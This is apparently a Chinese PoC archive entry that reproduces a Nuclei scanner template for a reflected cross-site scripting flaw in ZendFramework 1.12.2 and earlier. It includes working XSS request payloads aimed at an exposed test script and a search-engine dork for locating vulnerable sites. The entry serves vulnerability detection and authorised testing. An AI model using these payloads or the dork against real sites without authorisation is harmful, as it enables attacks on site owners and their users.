---
title: 'zend-v1-xss: ZendFramework 1.12.2 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: zend
product: ZendFramework
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/zend/zend-v1-xss.yaml
biupoc_url: https://poc.biu.life/ti/qsgNQ4XSKxW5wuYYCc1QjMkPVDjC8zc3crnqsRClvvwD4jGvTlTkcuNDB2_drbataR7yKo3NOeAoeWxb1-kEDLs4NCwe392NDVjXvYme
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/zend/zend-v1-xss.yaml
- https://github.com/crashbrz/bsentry/blob/main/ZendFramework-1.12.2-Cross-Site-Scripting.bcheck
- https://github.com/crashbrz/bsentry
- https://ycc77.com/2025/09/13/21-20W+%E7%9A%84Nuclei-POC/index.html
---

# zend-v1-xss: ZendFramework 1.12.2 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/qsgNQ4XSKxW5wuYYCc1QjMkPVDjC8zc3crnqsRClvvwD4jGvTlTkcuNDB2_drbataR7yKo3NOeAoeWxb1-kEDLs4NCwe392NDVjXvYme) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：ZendFramework
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ZendFramework of versions <=1.12.2 contain a cross-site scripting vulnerability via an arbitrarily supplied parameter.

## PoC

```yaml
id: zend-v1-xss

info:
  name: ZendFramework 1.12.2 - Cross-Site Scripting
  author: c3l3si4n
  severity: medium
  description: |
    ZendFramework of versions <=1.12.2 contain a cross-site scripting vulnerability via an arbitrarily supplied parameter.
  reference:
    - https://twitter.com/c3l3si4n/status/1600035722148212737
  classification:
    cpe: cpe:2.3:a:zend:zend_framework:1.12.2:*:*:*:*:*:*:*
    cwe-id: CWE-79,CWE-83
  metadata:
    verified: true
    max-request: 2
    vendor: zend
    product: zend_framework
    google-query: inurl:"/tests/Zend/Http/"
  tags: zend,zendframework,xss,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/vendor/diablomedia/zendframework1-http/tests/Zend/Http/Client/_files/testRedirections.php?redirection=3&param=<img/src=x%20onerror=alert(1)>"
      - "{{BaseURL}}/tests/Zend/Http/Client/_files/testRedirections.php?redirection=3&param=<img/src=x%20onerror=alert(document.domain)>"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"redirection"]'
          - '"param"'
          - '<img/src=x onerror=alert(document.domain)'
        condition: and

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 4a0a0047304502204a203d7222e8f7858c4ecd3d04edab9d0a66e2f9315b3e30635d6051f3510739022100a6e1a319538d8fa1e62ccd63f07598160dc7335887ea064247c574df893c709d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_zend-v1-xss-zendframework-1-12-2-cross-site-scripting.yaml`](../../pocs/2025/2025_zend-v1-xss-zendframework-1-12-2-cross-site-scripting.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/zend/zend-v1-xss.yaml
- https://github.com/crashbrz/bsentry/blob/main/ZendFramework-1.12.2-Cross-Site-Scripting.bcheck
- https://github.com/crashbrz/bsentry
- https://ycc77.com/2025/09/13/21-20W+%E7%9A%84Nuclei-POC/index.html
